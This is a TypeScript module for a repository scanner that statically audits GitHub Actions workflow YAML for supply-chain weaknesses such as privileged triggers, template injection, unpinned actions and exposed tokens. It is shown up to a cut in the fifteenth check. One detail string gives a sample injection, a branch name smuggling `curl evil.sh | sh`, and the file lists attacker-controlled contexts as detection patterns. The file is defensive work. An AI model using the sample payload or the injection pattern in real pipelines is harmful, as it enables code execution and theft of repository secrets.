// ─────────────────────────────────────────────────────────────────────────────
// CI / CD WORKFLOW FAMILY — GitHub Actions, read as configuration.
//
// WHY THIS EXISTS. `.github/workflows/*.yml` was already being fetched into every
// repo snapshot (native-repo.ts CONFIG_PATTERNS) and NOTHING read it. The whole of
// Pulse's CI knowledge was one check — `has_ci`, "is there a workflow file" — which
// passes for a pipeline that is actively exfiltrating the repository's secrets.
//
// The build pipeline is the highest-privilege thing most projects own: it holds
// publish tokens, cloud credentials and write access to the repo itself, and it
// executes on events an outsider can trigger. Two of the largest supply-chain
// incidents of the last two years (SpotBugs, Nov 2024; the Nx `s1ngularity` npm
// token theft, Aug 2025 — 2,349 secrets across 190+ organisations) were the same
// two-line mistake: `pull_request_target` plus an interpolated attacker-controlled
// string. Both are statically visible in the YAML.
//
// RULE PROVENANCE. The rules here are drawn from GitHub's own "Secure use
// reference" hardening guide and from `zizmor`, the reference static analyser for
// Actions (its audit list is the closest thing this space has to a standard).
// Citations per check live in docs/platform-check-sources.md.
//
// ⚠️ THIS FAMILY PARSES YAML WITHOUT A YAML PARSER, on purpose — the repo has no
// YAML dependency and adding one to read config in a scanner is not worth the
// supply-chain surface. That constrains what can be asked honestly:
//
//   • Structure that survives a line-oriented read (a `uses:` value, a `run:` body,
//     a top-level key, block indentation) is fair game.
//   • Anything needing real document semantics — resolving an anchor, following a
//     reusable workflow, knowing which job a step belongs to across a merge key —
//     is NOT asked. A check that would need it is either scoped to the common
//     formatting or left out entirely.
//
// Everything here is SKIPPED when the repo has no workflows, never failed: a
// project with no CI is graded by `has_ci`, and grading it twice would punish the
// same absence in two places.
// ─────────────────────────────────────────────────────────────────────────────

import { CATEGORIES } from "./categories";
import type { PulseScanCheckInput } from "@/types/pulse";
import type { RepoSnapshot } from "./native-mobile";
import { actionMajor, ciSteps, NEVER, readOtherCi, readWorkflows, stepCaches, type CiUse } from "./ci-commands";
import { ciDefinitions, type CiDefinition } from "./repo-basics";

/** Cap on how many offending sites a detail line quotes. */
const MAX_QUOTED = 4;

/**
 * Contexts an outsider can write to, which therefore must never be interpolated
 * into a shell body. This list is the substance of the template-injection check —
 * `github.event.pull_request.title` is attacker-controlled, `github.repository` is
 * not, and treating them alike produces either noise or a miss.
 *
 * Sourced from GitHub's "Understanding the risk of script injections".
 */
const UNTRUSTED_CONTEXTS = [
  "github.event.issue.title",
  "github.event.issue.body",
  "github.event.pull_request.title",
  "github.event.pull_request.body",
  "github.event.pull_request.head.ref",
  "github.event.pull_request.head.label",
  "github.event.pull_request.head.repo.default_branch",
  "github.event.comment.body",
  "github.event.review.body",
  "github.event.review_comment.body",
  "github.event.discussion.title",
  "github.event.discussion.body",
  "github.event.head_commit.message",
  "github.event.head_commit.author.name",
  "github.event.head_commit.author.email",
  "github.event.commits",
  "github.event.workflow_run.head_branch",
  "github.event.workflow_run.head_commit.message",
  "github.head_ref",
];

/**
 * Triggers that give a fork's code access to the base repo's secrets and token.
 *
 * Built by .add() rather than written as an array literal on purpose: the registry
 * drift guard reads a two-string array whose first element is snake_case as a
 * check-catalogue row, so an array literal here is picked up as an unregistered
 * checkKey. Same trap as the three-string tuples in CLAUDE.md §37.6 — restructure
 * the code, never loosen the guard. (Note the trigger names are deliberately not
 * written side by side in this comment either: the guard reads comments too, which
 * is how the previous fix's own explanation went on to trip it.)
 */
const DANGEROUS_TRIGGERS: ReadonlySet<string> = new Set<string>()
  .add("pull_request_target")
  .add("workflow_run");

export interface WorkflowFile {
  path: string;
  text: string;
}

/** Every `.github/workflows/*.yml` in the snapshot. */
export function workflowFiles(snapshot: RepoSnapshot): WorkflowFile[] {
  const out: WorkflowFile[] = [];
  for (const [path, text] of snapshot.files) {
    if (!/^\.github\/workflows\/[^/]+\.ya?ml$/i.test(path)) continue;
    // Nobody indents by 200: a line of 200,000 spaces would keep the line rules below busy for a minute.
    out.push({ path, text: text.replace(/[ \t]{200,}/g, " ".repeat(200)) });
  }
  return out.sort((a, b) => a.path.localeCompare(b.path));
}

/**
 * Strip YAML comments without destroying strings.
 *
 * `#` only starts a comment at the start of a line or after whitespace — `foo#bar`
 * and `image: alpine@sha256:ab#cd` are values, not comments. Getting this wrong
 * silently truncates `uses:` pins and makes the SHA-pinning check report failures
 * that are not there. Quoted `#` is preserved for the same reason.
 */
export function stripYamlComments(text: string): string {
  return text
    .split("\n")
    .map((line) => {
      let quote: string | null = null;
      for (let i = 0; i < line.length; i++) {
        const ch = line[i];
        if (quote) {
          if (ch === quote && line[i - 1] !== "\\") quote = null;
          continue;
        }
        if (ch === '"' || ch === "'") {
          quote = ch;
          continue;
        }
        if (ch === "#" && (i === 0 || /\s/.test(line[i - 1]))) return line.slice(0, i);
      }
      return line;
    })
    .join("\n");
}

/** The `uses:` reference on every step, with the line it came from. */
export function usesRefs(text: string): { ref: string; line: string }[] {
  const out: { ref: string; line: string }[] = [];
  for (const line of stripYamlComments(text).split("\n")) {
    const m = /^\s*-?\s*uses:\s*["']?([^"'\s]+)["']?\s*$/.exec(line);
    if (m) out.push({ ref: m[1], line: line.trim() });
  }
  return out;
}

/**
 * The body of every `run:` step.
 *
 * Handles both the inline form (`run: echo hi`) and the block form
 * (`run: |` followed by an indented body), because the injection payloads that
 * matter in practice are multi-line scripts.
 */
export function runBodies(text: string): string[] {
  const lines = stripYamlComments(text).split("\n");
  const bodies: string[] = [];
  for (let i = 0; i < lines.length; i++) {
    const m = /^(\s*)-?\s*run:\s*(.*)$/.exec(lines[i]);
    if (!m) continue;
    const indent = m[1].length;
    const inline = m[2].trim();
    if (inline && inline !== "|" && inline !== ">" && !/^[|>][-+]?\d*$/.test(inline)) {
      bodies.push(inline);
      continue;
    }
    const block: string[] = [];
    for (let j = i + 1; j < lines.length; j++) {
      const cur = lines[j];
      if (cur.trim() === "") {
        block.push("");
        continue;
      }
      const curIndent = cur.length - cur.trimStart().length;
      if (curIndent <= indent) break;
      block.push(cur);
      i = j;
    }
    bodies.push(block.join("\n"));
  }
  return bodies;
}

/** Splits a GitHub expression on `&&` or `||`, outside brackets only. */
function splitExpression(expression: string, operator: "&&" | "||"): string[] {
  const parts: string[] = [];
  let depth = 0;
  let from = 0;
  for (let i = 0; i < expression.length; i++) {
    if (expression[i] === "(") depth++;
    else if (expression[i] === ")") depth--;
    else if (depth === 0 && expression.startsWith(operator, i)) {
      parts.push(expression.slice(from, i));
      from = i + 2;
      i++;
    }
  }
  parts.push(expression.slice(from));
  return parts;
}

/** True only when this condition cannot hold for a run that a pull request started:
 *  one side of an `&&` rules it out, or every side of an `||` does. */
function rulesOutPullRequests(condition: string): boolean {
  let text = condition.trim().replace(/^\$\{\{([\s\S]*)\}\}$/, "$1").trim();
  for (let inner = /^\(([\s\S]*)\)$/.exec(text); inner; inner = /^\(([\s\S]*)\)$/.exec(text)) {
    let depth = 0;
    if ([...inner[1]].some((c) => (c === "(" ? void depth++ : c === ")" ? --depth < 0 : false))) break;
    text = inner[1].trim();
  }
  const either = splitExpression(text, "||");
  if (either.length > 1) return either.every(rulesOutPullRequests);
  const both = splitExpression(text, "&&");
  if (both.length > 1) return both.some(rulesOutPullRequests);
  // Either what started the run before this one, or what started this one: by hand is not a stranger.
  return /^github\.(?:event\.workflow_run\.event|event_name)\s*==\s*["'](?:push|schedule|workflow_dispatch|release)["']$/.test(text);
}

/** The workflow's jobs: name, `if:` condition, `needs:` list and full text. */
function workflowJobs(text: string): { name: string; condition: string; needs: string[]; body: string }[] {
  const lines = stripYamlComments(text).split("\n");
  const start = lines.findIndex((l) => /^jobs\s*:\s*$/.test(l));
  if (start < 0) return [];
  const width = (l: string) => l.length - l.trimStart().length;
  const jobs: { name: string; lines: string[] }[] = [];
  let indent = -1;
  for (const line of lines.slice(start + 1)) {
    if (line.trim() === "") { jobs.at(-1)?.lines.push(line); continue; }
    if (width(line) === 0) break;
    if (indent < 0) indent = width(line);
    const name = width(line) === indent ? /^\s*["']?([\w-]+)["']?\s*:/.exec(line)?.[1] : undefined;
    if (name) jobs.push({ name, lines: [] });
    else jobs.at(-1)?.lines.push(line);
  }
  return jobs.map(({ name, lines: body }) => {
    const keyIndent = width(body.find((l) => l.trim() !== "") ?? "");
    const value = (key: string) => {
      const at = body.findIndex((l) => width(l) === keyIndent && new RegExp(`^\\s*${key}\\s*:`).test(l));
      if (at < 0) return "";
      const rest: string[] = [];
      for (const l of body.slice(at + 1)) {
        if (l.trim() !== "" && width(l) <= keyIndent && !/^\s*-\s/.test(l)) break;
        rest.push(l.trim());
      }
      return [body[at].replace(/^\s*[\w-]+\s*:\s*/, "").replace(/^[|>][-+]?\s*$/, ""), ...rest].join(" ").trim();
    };
    return {
      name,
      condition: value("if").replace(/^(["'])([\s\S]*)\1$/, "$2"),
      needs: value("needs").replace(/[[\]"',]/g, " ").split(/\s+/).filter((n) => /^\w[\w-]*$/.test(n)),
      body: body.join("\n"),
    };
  });
}

/**
 * The workflow with every job a pull request cannot reach taken out: jobs whose own `if:` says
 * so, and jobs that wait for one of those (a skipped job skips what needs it, unless that job
 * says `always()` or similar). A condition on one job, or in a comment, vouches for nothing else.
 */
export function withoutTrustedJobs(text: string): { text: string; allTrusted: boolean } {
  const jobs = workflowJobs(text);
  const trusted = new Set(jobs.filter((j) => rulesOutPullRequests(j.condition)).map((j) => j.name));
  if (trusted.size === 0) return { text, allTrusted: false };
  for (let grew = true; grew; ) {
    grew = false;
    for (const j of jobs) {
      if (trusted.has(j.name) || /\b(?:always|failure|cancelled)\s*\(/.test(j.condition) || !j.needs.some((n) => trusted.has(n))) continue;
      trusted.add(j.name);
      grew = true;
    }
  }
  let rest = stripYamlComments(text);
  for (const j of jobs) if (trusted.has(j.name) && j.body.trim() !== "") rest = rest.replace(j.body, () => "");
  return { text: rest, allTrusted: trusted.size === jobs.length };
}

/** Can a stranger's pull request start this workflow_run workflow? Not when every job says it only
 *  follows a push, or when every workflow it waits for is here and none runs on a pull request. */
export function workflowRunIsTrusted(text: string, workflows: Map<string, string>): boolean {
  if (withoutTrustedJobs(text).allTrusted) return true;
  const list = /\bworkflow_run\s*:\s*(?:#.*)?\n(?:[ \t]+(?!workflows).*\n)*?[ \t]+workflows\s*:\s*(\[[^\]]*\]|(?:.*\n(?:[ \t]*-.*(?:\n|$))+)|.+)/.exec(text)?.[1];
  const names = [...(list ?? "").matchAll(/"([^"]+)"|'([^']+)'|(?:^|[[,-])\s*([^\s"'[\],-][^"'[\],\n]*)/gm)].map((m) => (m[1] ?? m[2] ?? m[3]).trim()).filter(Boolean);
  if (names.length === 0) return false;
  const upstream = names.map((name) => [...workflows.values()].find((w) => /^name\s*:\s*["']?(.*?)["']?\s*$/m.exec(w)?.[1] === name));
  // workflow_run, issues and comments run on the default branch, so their head commit is the
  // project's own; only a pull request event can hand on a fork's.
  const FROM_OUTSIDE = new Set(["pull_request", "pull_request_target", "pull_request_review", "pull_request_review_comment"]);
  return upstream.every((w) => w !== undefined && !triggers(w).some((t) => FROM_OUTSIDE.has(t)));
}

/** The `on:` trigger names declared by a workflow. */
export function triggers(text: string): string[] {
  const body = stripYamlComments(text);
  const found = new Set<string>();
  // Inline form: `on: push` / `on: [push, pull_request]`
  const inline = /^on:\s*(.+)$/m.exec(body);
  if (inline) {
    const value = inline[1].trim();
    if (value && !value.startsWith("#")) {
      for (const t of value.replace(/[[\]]/g, "").split(",")) {
        const name = t.trim();
        if (/^[a-z_]+$/.test(name)) found.add(name);
      }
    }
  }
  // Block form: `on:` then indented trigger keys. A trigger is a DIRECT child of `on:`,
  // at whatever indent the first child uses: YAML allows any width, and a 4-space
  // workflow used to yield no triggers at all (so pull_request_target went unseen).
  const lines = body.split("\n");
  for (let i = 0; i < lines.length; i++) {
    if (!/^["']?on["']?:\s*$/.test(lines[i])) continue;
    let childIndent = -1;
    for (let j = i + 1; j < lines.length; j++) {
      const cur = lines[j];
      if (cur.trim() === "") continue;
      const indent = cur.length - cur.trimStart().length;
      if (indent === 0) break;
      if (childIndent === -1) childIndent = indent;
      const key = /^\s+["']?([a-z_]+)["']?:/.exec(cur);
      if (key && indent === childIndent) found.add(key[1]);
    }
  }
  return [...found];
}

/** A commit SHA pin — 40 hex characters. Tags and branches are mutable. */
function isShaPinned(ref: string): boolean {
  return /@[0-9a-f]{40}$/i.test(ref);
}

/** Local (`./path`) and reusable-workflow refs are not third-party actions. */
function isThirdParty(ref: string): boolean {
  if (ref.startsWith("./") || ref.startsWith("docker://")) return false;
  return /^[\w.-]+\/[\w.-]+/.test(ref);
}

/** First-party actions published by GitHub itself. */
function isGitHubOwned(ref: string): boolean {
  return /^(actions|github)\//i.test(ref);
}

function quote(items: string[]): string {
  const shown = items.slice(0, MAX_QUOTED);
  const more = items.length - shown.length;
  return shown.join(", ") + (more > 0 ? `, +${more} more` : "");
}

/**
 * Evaluate the CI/CD family.
 *
 * Every check reports SKIPPED when the repo has no workflow files — "we did not
 * look" rather than "it is not there", which is the rule the rest of this codebase
 * is built on (CLAUDE.md §35).
 */
export function evaluateCiWorkflowChecks(snapshot: RepoSnapshot): PulseScanCheckInput[] {
  const files = workflowFiles(snapshot);
  const checks: PulseScanCheckInput[] = [];

  const add = (
    checkKey: string,
    label: string,
    status: PulseScanCheckInput["status"],
    detail: string,
    extra?: Partial<PulseScanCheckInput>,
  ) => {
    checks.push({
      category: CATEGORIES.BUILD_PIPELINE,
      checkKey,
      label,
      status,
      confidence: "HIGH",
      detail,
      ...extra,
    });
  };

  if (files.length === 0) {
    // The repo may genuinely have no CI, or may use GitLab/CircleCI/Jenkins. Either
    // way this family measured nothing, and says so once per check rather than
    // scoring an absence it did not investigate.
    const reason =
      "No GitHub Actions workflow files were found in this repository, so the CI/CD family did not run. " +
      "If the project builds on another system (GitLab CI, CircleCI, Jenkins, Buildkite), these checks do not " +
      "apply to it — Pulse reads GitHub Actions only. Whether CI exists at all is graded separately by the " +
      "repository checks.";
    const elsewhere = otherCi(snapshot);
    for (const [key, label] of CI_CHECK_CATALOGUE) {
      // The two questions any CI system can answer, when another one is here.
      if (elsewhere && key === "ci_runs_tests") addUse(add, key, label, TESTS_COPY, elsewhere.use.tests, elsewhere.unread);
      else if (elsewhere && key === "ci_runs_lint") addUse(add, key, label, LINT_COPY, elsewhere.use.lint, elsewhere.unread);
      else add(key, label, "SKIPPED", reason, { confidenceReason: "No GitHub Actions workflows in this repository." });
    }
    return checks;
  }

  const parsed = files.map((f) => ({
    ...f,
    body: stripYamlComments(f.text),
    triggers: triggers(f.text),
    uses: usesRefs(f.text),
    runs: runBodies(f.text),
  }));

  const name = (p: string) => p.replace(/^\.github\/workflows\//, "");

  // ── 1. Dangerous triggers ──────────────────────────────────────────────────
  // A workflow_run that only ever follows the project's own pushes hands nothing to a fork.
  const texts = new Map(files.map((f) => [f.path, f.text]));
  const dangerousIn = (f: (typeof parsed)[number]) =>
    f.triggers.filter((t) => DANGEROUS_TRIGGERS.has(t) && !(t === "workflow_run" && workflowRunIsTrusted(f.text, texts)));
  const dangerous = parsed.filter((f) => dangerousIn(f).length > 0);
  const guarded = parsed.filter((f) => dangerousIn(f).length === 0 && f.triggers.some((t) => DANGEROUS_TRIGGERS.has(t)));
  add(
    "ci_dangerous_triggers",
    "No workflow runs fork code with the repository's secrets",
    dangerous.length === 0 ? "PASS" : "WARN",
    dangerous.length === 0
      ? (guarded.length > 0
          ? `${quote(guarded.map((f) => name(f.path)))}: only follows this project's own pushes, never a pull request. No other workflow uses `
          : "No workflow uses ") + "pull_request_target or workflow_run. Those two triggers run in the context of the base " +
        "repository — with its secrets and a write-scoped token — while the code under test comes from the fork, " +
        "which is what makes them the starting point for most Actions supply-chain compromises."
      : `${quote(dangerous.map((f) => name(f.path)))} use ${quote([
          ...new Set(dangerous.flatMap(dangerousIn)),
        ])}. These run with the base repository's secrets and a write-scoped token while executing in response to ` +
        "an outsider's pull request. That is legitimate for jobs that never check out or execute the fork's code " +
        "(labelling, triage). It is a full repository compromise if the workflow checks out the PR head and runs " +
        "anything from it — a build, a test, an install script. Confirm which of the two this is.",
  );

  // ── 2. Template injection ──────────────────────────────────────────────────
  // The specific two-line mistake behind the SpotBugs and Nx incidents.
  const injectionSites: string[] = [];
  for (const f of parsed) {
    for (const body of f.runs) {
      for (const ctx of UNTRUSTED_CONTEXTS) {
        if (body.includes(`\${{ ${ctx}`) || body.includes(`\${{${ctx}`)) {
          injectionSites.push(`${name(f.path)} → ${ctx}`);
        }
      }
    }
  }
  const uniqueInjection = [...new Set(injectionSites)];
  add(
    "ci_template_injection",
    "Attacker-controlled text is never interpolated into a shell script",
    uniqueInjection.length === 0 ? "PASS" : "FAIL",
    uniqueInjection.length === 0
      ? "No run: step interpolates a context an outsider can write to. Titles, branch names, commit messages and " +
        "comment bodies are all attacker-supplied; expanding one directly into a shell body executes it."
      : `${quote(uniqueInjection)} — an outsider controls the contents of these values, and \${{ }} expansion happens ` +
        "BEFORE the shell sees the script, so the text is substituted as code rather than passed as data. A branch " +
        'named `a"; curl evil.sh | sh; #` runs. Fix by binding the value to an env var (env: TITLE: ${{ … }}) and ' +
        'referring to "$TITLE" inside the script, which passes it as data.',
    uniqueInjection.length > 0 ? { evidence: uniqueInjection.slice(0, MAX_QUOTED).join("; ") } : undefined,
  );

  // ── 3. The combination that is materially worse than either half ───────────
  const injectionInDangerous = parsed.some(
    (f) =>
      f.triggers.some((t) => DANGEROUS_TRIGGERS.has(t)) &&
      // Both spellings, as ci_template_injection matches: `${{ ctx` and `${{ctx`.
      f.runs.some((body) => UNTRUSTED_CONTEXTS.some((c) => body.includes(`\${{ ${c}`) || body.includes(`\${{${c}`))),
  );
  add(
    "ci_privileged_injection",
    "No privileged trigger is combined with an injectable expression",
    injectionInDangerous ? "FAIL" : "PASS",
    injectionInDangerous
      ? "A workflow triggered by pull_request_target or workflow_run also interpolates attacker-controlled text into " +
        "a shell step. This exact pair is the mechanism behind the SpotBugs maintainer PAT theft (2024) and the Nx " +
        "npm-token compromise (2025): the trigger supplies the secrets, the interpolation supplies the code " +
        "execution. Treat this as an active exposure of every secret the workflow can read, not as a hardening task."
      : "No workflow both runs with base-repository privileges and interpolates attacker-controlled text. Either " +
        "alone is a risk to manage; together they are remote code execution with your secrets attached.",
  );

  // ── 4. Action pinning ──────────────────────────────────────────────────────
  const thirdParty = parsed.flatMap((f) =>
    f.uses
      // A reusable workflow in THIS repository referenced as owner/repo/…@ref is the
      // repository's own code, reviewed by the same people as the caller — not an
      // upstream supply-chain input.
      .filter(
        (u) =>
          isThirdParty(u.ref) && !u.ref.toLowerCase().startsWith(`${snapshot.owner}/${snapshot.repo}/`.toLowerCase()),
      )
      .map((u) => ({ ...u, file: name(f.path) })),
  );
  const unpinnedExternal = thirdParty.filter((u) => !isGitHubOwned(u.ref) && !isShaPinned(u.ref));
  add(
    "ci_actions_sha_pinned",
    "Third-party actions are pinned to a commit SHA",
    thirdParty.length === 0
      ? "SKIPPED"
      : unpinnedExternal.length === 0
        ? "PASS"
        : "WARN",
    thirdParty.length === 0
      ? "This repository's workflows use no third-party actions, so there is nothing to pin."
      : unpinnedExternal.length === 0
        ? "Every third-party action is pinned to a full commit SHA, so a compromised or retagged upstream release " +
          "cannot change what runs in this pipeline."
        : `${quote([...new Set(unpinnedExternal.map((u) => u.ref))])} are referenced by tag or branch rather than by ` +
          "commit SHA. Tags are mutable: whoever controls the action's repository can move `v4` to new code, and it " +
          "runs here on the next build with whatever secrets the job holds. Pin to the 40-character SHA " +
          "(`owner/action@a1b2c3…  # v4.1.0`). Actions published by GitHub itself are excluded from this check.",
    unpinnedExternal.length > 0
      ? { evidence: [...new Set(unpinnedExternal.map((u) => u.ref))].slice(0, MAX_QUOTED).join(", ") }
      : undefined,
  );

  // ── 5. Mutable branch refs — the worst case of the above ───────────────────
  const branchPinned = thirdParty.filter((u) => /@(main|master|dev|develop|latest|HEAD)$/i.test(u.ref));
  add(
    "ci_actions_branch_ref",
    "No action is pulled from a moving branch",
    branchPinned.length === 0 ? "PASS" : "FAIL",
    branchPinned.length === 0
      ? "No workflow references an action by branch name."
      : `${quote([...new Set(branchPinned.map((u) => u.ref))])} track a branch. Unlike a version tag, a branch is ` +
        "expected to change — every push to that branch is deployed straight into this pipeline " +
        "with no review, no version bump and no signal that anything changed.",
  );

  // ── 6. Token permissions ───────────────────────────────────────────────────
  // A reusable workflow (on: workflow_call only) runs with the token its CALLER grants
  // and cannot fall back to the repository default on its own — the caller is graded.
  const scoped = parsed.filter((f) => !(f.triggers.length > 0 && f.triggers.every((t) => t === "workflow_call")));
  const withPermissions = scoped.filter((f) => /^\s*permissions:/m.test(f.body));
  const writeAll = parsed.filter((f) => /permissions:\s*write-all/.test(f.body));
  add(
    "ci_token_permissions",
    "Workflows declare least-privilege token permissions",
    writeAll.length > 0 ? "FAIL" : withPermissions.length === scoped.length ? "PASS" : "WARN",
    writeAll.length > 0
      ? `${quote(writeAll.map((f) => name(f.path)))} grant permissions: write-all, which hands every job a token ` +
        "that can push code, publish packages, edit issues and alter releases. One compromised step — a malicious " +
        "dependency in a build, a typosquatted action — inherits all of it."
      : scoped.length === 0
        ? "Every workflow here is a reusable workflow (on: workflow_call only), which runs with the token its " +
          "caller grants. Callers outside this repository are not visible to Pulse, so their permissions are " +
          "graded where they live."
        : withPermissions.length === scoped.length
        ? "Every workflow declares an explicit permissions block, so the GITHUB_TOKEN is scoped rather than " +
          "inheriting the repository-wide default."
        : `${scoped.length - withPermissions.length} of ${scoped.length} workflows declare no permissions: block ` +
          `(${quote(scoped.filter((f) => !/^\s*permissions:/m.test(f.body)).map((f) => name(f.path)))}). They fall ` +
          "back to the repository default, which on older repositories is read/write across the board. Add " +
          "`permissions: contents: read` at the top and widen it per job only where a job genuinely writes.",
  );

  // ── 7. Blanket secret inheritance ──────────────────────────────────────────
  const inherits = parsed.filter((f) => /secrets:\s*inherit/.test(f.body));
  add(
    "ci_secrets_inherit",
    "Reusable workflows receive named secrets, not the whole set",
    inherits.length === 0 ? "PASS" : "WARN",
    inherits.length === 0
      ? "No workflow passes `secrets: inherit`, so a called workflow only receives the secrets it was explicitly given."
      : `${quote(inherits.map((f) => name(f.path)))} pass \`secrets: inherit\`, handing the called workflow every ` +
        "secret in the repository and its environments — including ones it has no use for. Pass the two or three it " +
        "needs by name instead, so a change to the called workflow cannot quietly widen its reach.",
  );

  // ── 8. Whole-context secret exposure ───────────────────────────────────────
  const dumped = parsed.filter((f) => /toJSON\(\s*secrets\s*\)/i.test(f.body));
  add(
    "ci_secrets_serialised",
    "The secrets context is never serialised wholesale",
    dumped.length === 0 ? "PASS" : "FAIL",
    dumped.length === 0
      ? "No workflow serialises the entire secrets context."
      : `${quote(dumped.map((f) => name(f.path)))} call toJSON(secrets), which materialises every secret as one ` +
        "string. Actions' log masking works on individual known values; a serialised blob defeats it in the common " +
        "cases (encoded, chunked or wrapped output) and any step in the job can read the lot.",
  );

  // ── 9. Persisted git credentials ───────────────────────────────────────────
  const checkouts = parsed.filter((f) => f.uses.some((u) => /^actions\/checkout@/i.test(u.ref)));
  const persisting = checkouts.filter((f) => !/persist-credentials:\s*false/i.test(f.body));
  add(
    "ci_persist_credentials",
    "Checkout does not leave a usable token on disk",
    checkouts.length === 0
      ? "SKIPPED"
      : persisting.length === 0
        ? "PASS"
        : "WARN",
    checkouts.length === 0
      ? "No workflow uses actions/checkout, so there is no checkout credential to persist."
      : persisting.length === 0
        ? "Every checkout sets persist-credentials: false, so the job's token is not written into .git/config where " +
          "later steps — and anything they execute — could read it."
        : `${quote(persisting.map((f) => name(f.path)))} check out without persist-credentials: false. By default ` +
          "actions/checkout writes the GITHUB_TOKEN into the local .git/config so later git commands can push. Any " +
          "code that runs afterwards — a build script, a test, a postinstall hook from a dependency — can read it " +
          "out of the working directory and use it against this repository.",
  );

  // ── 10. Self-hosted runners ────────────────────────────────────────────────
  const selfHosted = parsed.filter((f) => /runs-on:.*self-hosted/i.test(f.body));
  const selfHostedPublicTrigger = selfHosted.filter((f) =>
    f.triggers.some((t) => t === "pull_request" || t === "pull_request_target"),
  );
  add(
    "ci_self_hosted_runner",
    "Self-hosted runners are not exposed to fork pull requests",
    selfHosted.length === 0
      ? "SKIPPED"
      : selfHostedPublicTrigger.length === 0
        ? "PASS"
        : "WARN",
    selfHosted.length === 0
      ? "This repository's workflows all run on GitHub-hosted runners, which are destroyed after each job."
      : selfHostedPublicTrigger.length === 0
        ? "Self-hosted runners are used, but not on pull-request triggers — so a fork cannot execute code on the " +
          "persistent machine."
        : `${quote(selfHostedPublicTrigger.map((f) => name(f.path)))} run pull-request builds on a self-hosted ` +
          "runner. A self-hosted runner is not destroyed between jobs, so anything a fork's build leaves behind — a " +
          "modified tool on PATH, a poisoned cache, a background process — is present for the next job, which may be " +
          "a release. If the repository is public this is the documented worst case for self-hosted runners.",
  );

  // ── 11. Deprecated command interface ───────────────────────────────────────
  const unsecure = parsed.filter((f) => /ACTIONS_ALLOW_UNSECURE_COMMANDS/i.test(f.body));
  add(
    "ci_unsecure_commands",
    "The deprecated set-env command interface is not re-enabled",
    unsecure.length === 0 ? "PASS" : "FAIL",
    unsecure.length === 0
      ? "No workflow sets ACTIONS_ALLOW_UNSECURE_COMMANDS."
      : `${quote(unsecure.map((f) => name(f.path)))} set ACTIONS_ALLOW_UNSECURE_COMMANDS, re-enabling the ` +
        "`::set-env::` and `::add-path::` workflow commands. These were disabled by GitHub because any process that " +
        "can write to stdout — including a dependency's build script — can use them to set environment variables and " +
        "prepend to PATH for every later step.",
  );

  // ── 12. GITHUB_ENV written from untrusted input ────────────────────────────
  const envWrites: string[] = [];
  for (const f of parsed) {
    for (const body of f.runs) {
      if (!/>>\s*"?\$(\{)?GITHUB_(ENV|PATH)/.test(body)) continue;
      if (UNTRUSTED_CONTEXTS.some((c) => body.includes(`\${{ ${c}`))) envWrites.push(name(f.path));
    }
  }
  add(
    "ci_github_env_untrusted",
    "GITHUB_ENV is not written from attacker-controlled values",
    envWrites.length === 0 ? "PASS" : "FAIL",
    envWrites.length === 0
      ? "No step writes attacker-controlled text into GITHUB_ENV or GITHUB_PATH."
      : `${quote([...new Set(envWrites)])} append attacker-controlled text to GITHUB_ENV or GITHUB_PATH. Those files ` +
        "set environment variables and PATH entries for every subsequent step in the job, so a crafted value can " +
        "redirect a later command to an attacker's binary (for example by prepending a directory containing a fake " +
        "`npm`) — code execution one step removed from the injection.",
  );

  // ── 13. Spoofable actor conditions ─────────────────────────────────────────
  const actorGuards = parsed.filter((f) => /github\.actor\s*==\s*['"][^'"]*\[bot\]['"]/i.test(f.body));
  add(
    "ci_bot_condition",
    "Privileged steps are not gated on a spoofable actor name",
    actorGuards.length === 0 ? "PASS" : "WARN",
    actorGuards.length === 0
      ? "No workflow gates behaviour on a `github.actor == '…[bot]'` comparison."
      : `${quote(actorGuards.map((f) => name(f.path)))} compare github.actor to a bot name. That value reflects who ` +
        "triggered the run, not who authored the code, and it can be influenced — a pull request opened by a bot on " +
        "behalf of a contributor still carries the contributor's commits. If this guard protects an auto-merge or a " +
        "release, gate on the event payload's verified fields instead.",
  );

  // ── 14. Hardcoded registry credentials ─────────────────────────────────────
  // Only a PASSWORD is a credential: `username: octocat` or `username: AWS` beside
  // `password: ${{ secrets.X }}` is the documented way to log in to a registry. A throwaway
  // word is what a test database in `services:` is given, and it opens nothing.
  const THROWAWAY = /^(?:postgres|password|passw0rd|test\w*|root|secret|example|admin|guest|dummy|changeme|change_me|placeholder|ci|user|mysql|ignored|unused|none|null|true|false)$/i;
  const hardcodedCreds = parsed.filter((f) =>
    [...f.body.matchAll(/^[ \t]*(?:-[ \t]+)?password:[ \t]*(?:"([^"\n]+)"|'([^'\n]+)'|([^\s"'#][^\n]*?))[ \t]*$/gim)].some((m) => {
      const value = (m[1] ?? m[2] ?? m[3] ?? "").trim();
      if (value.includes("${{") || /\s/.test(value)) return false;
      // A variable by name (`$DB_PASSWORD`, `${PW}`, `$(cmd)`), a masked or `<placeholder>` value.
      // `$ecretPass99` only starts like one.
      if (/^\$(?:[A-Za-z_]+|[A-Z_][A-Z0-9_]*|env:\w+|[{(].*)$/.test(value) || /^(?:\*+|<.*|\{\{.*)$/.test(value)) return false;
      // YAML's own marks (alias, tag, block, list) mean something only outside quotes.
      if (m[3] !== undefined && /^[*{|>&![]/.test(value)) return false;
      return value.length >= 4 && !THROWAWAY.test(value);
    }),
  );
  add(
    "ci_hardcoded_credentials",
    "No workflow carries a literal username or password",
    hardcodedCreds.length === 0 ? "PASS" : "FAIL",
    hardcodedCreds.length === 0
      ? "Container and service credentials in workflows are supplied from the secrets context rather than written in."
      : `${quote(hardcodedCreds.map((f) => name(f.path)))} contain a password written into the file rather than a ` +
        "${{ secrets.* }} reference. Anything committed to the repository is readable by everyone with access to it " +
        "and is preserved in git history after removal — rotate the credential rather than only deleting the line.",
  );

  // ── 15. Plaintext transport ────────────────────────────────────────────────
  // Require an actual routable host after http:// — a public domain, a public IPv4
  // address, or a shell/expression variable (which could be anything). A bare
  // `${VAR#http://}` prefix-strip fetches nothing, and `.local`/private/single-label
  // hosts are service containers on the runner's own network.
  const httpUrls = parsed.filter((f) =>
    /\bhttp:\/\/(?!localhost\b|127\.|0\.0\.0\.0|10\.|192\.168\.|172\.(?:1[6-9]|2\d|3[01])\.)(?:\$|\d{1,3}(?:\.\d{1,3}){3}\b|(?:[a-z0-9-]+\.)+(?!local\b|internal\b|localhost\b)[a-z]{2,}(?![\w-]|\.[a-z0-9]))/i.test(
      f.body,
    ),
  );
  add(
    "ci_plaintext_downloads",
    "Build steps do not fetch over plain HTTP",
    httpUrls.length === 0 ? "PASS" : "WARN",
    httpUrls.length === 0
      ? "No workflow fetches from a plaintext http:// URL. Localhost, private-network and .local service addresses are excluded."
